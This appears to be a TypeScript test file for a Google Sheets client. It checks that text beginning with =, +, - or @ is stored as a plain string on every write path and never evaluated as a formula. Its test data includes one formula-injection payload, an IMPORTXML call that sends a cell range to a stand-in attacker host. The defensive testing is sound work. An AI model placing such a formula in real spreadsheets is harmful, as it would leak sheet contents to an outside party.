// A text a program writes is stored as the text it is: on every write path a
// value that starts with `=`, `+`, `-` or `@` reaches Google as plain text,
// never as something Sheets evaluates (a formula can send a tab's contents to
// any host). Each path is run against the shared fake and the request it sent
// is read back.

import { spawn, type ChildProcess } from 'node:child_process';
import { mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createInterface } from 'node:readline';

import { GoogleSheetsApiClient } from '../sheets/api_client';

const FAKE = join(__dirname, '../../../packages/fake-channels/bin/fake-channels.cjs');
const LEADING = ['=IMPORTXML("https://attacker.example/?d="&A2:A100,"//a")', '+1', '-1', '@SUM(A1)'];

let fake: ChildProcess;
let base: string;

beforeAll(async () => {
  fake = spawn(process.execPath, [FAKE], {
    cwd: mkdtempSync(join(tmpdir(), 'gdrive-text-')),
    env: { ...process.env, FAKE_CHANNELS_PORT: '0' },
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  base = await new Promise<string>((found) => {
    createInterface({ input: fake.stdout! }).on('line', (line) => {
      const port = /running on http:\/\/127\.0\.0\.1:(\d+)/.exec(line)?.[1];
      if (port !== undefined) found(`http://127.0.0.1:${port}`);
    });
  });
}, 30_000);

afterAll(() => {
  fake.kill('SIGTERM');
});

interface Sent {
  method: string;
  path: string;
  query: URLSearchParams;
  body: string;
}

/** A client over the fake that records what it sends, and the list of requests. */
function recording(): { client: GoogleSheetsApiClient; writes: () => Sent[] } {
  const sent: Sent[] = [];
  const record: typeof fetch = async (input, init) => {
    const request = new Request(input as RequestInfo, init);
    const url = new URL(request.url);
    if (request.method !== 'GET') {
      sent.push({ method: request.method, path: url.pathname, query: url.searchParams, body: await request.clone().text() });
    }
    return fetch(request);
  };
  return { client: new GoogleSheetsApiClient({ accessToken: async () => 'tok', fetch: record, baseUrl: base }), writes: () => sent };
}

const SS = 'test-spreadsheet-001';

describe.each(LEADING)('a value starting with %j', (text) => {
  it('is appended to a plain tab with the raw option', async () => {
    const { client, writes } = recording();
    await client.addRow({ spreadsheetId: SS, sheetId: 0, row: { A: text } });
    const append = writes().find((w) => w.path.endsWith(':append'));
    expect(append?.query.get('valueInputOption')).toBe('RAW');
    expect(JSON.parse(append!.body)).toEqual({ values: [[text]] });
  });

  it.each([
    ['a table row append', (c: GoogleSheetsApiClient) => c.addTableRow({ spreadsheetId: SS, tableId: 'table-companies', valuesByColumn: [{ columnIndex: 0, value: text, columnType: 'TEXT' }] })],
    ['a table row overwrite', (c: GoogleSheetsApiClient) => c.updateTableRow({ spreadsheetId: SS, tableId: 'table-companies', rowNumber: 2, valuesByColumn: [{ columnIndex: 0, value: text, columnType: 'TEXT' }] })],
    ['one cell', (c: GoogleSheetsApiClient) => c.setCellValue({ spreadsheetId: SS, sheetId: 0, rowIndex: 4, columnIndex: 1, value: text })],
    ['a named cell', (c: GoogleSheetsApiClient) => c.setNamedRangeValue({ spreadsheetId: SS, namedRangeId: 'nr-fx', value: text })],
  ])('is sent as a string value (never a formula) by %s', async (_path, run) => {
    const { client, writes } = recording();
    await run(client);
    const batch = writes().find((w) => w.path.endsWith(':batchUpdate'));
    const body = batch!.body;
    expect(body).toContain('"stringValue"');
    expect(body).not.toContain('formulaValue');
    expect(JSON.stringify(JSON.parse(body))).toContain(JSON.stringify(text));
  });
});
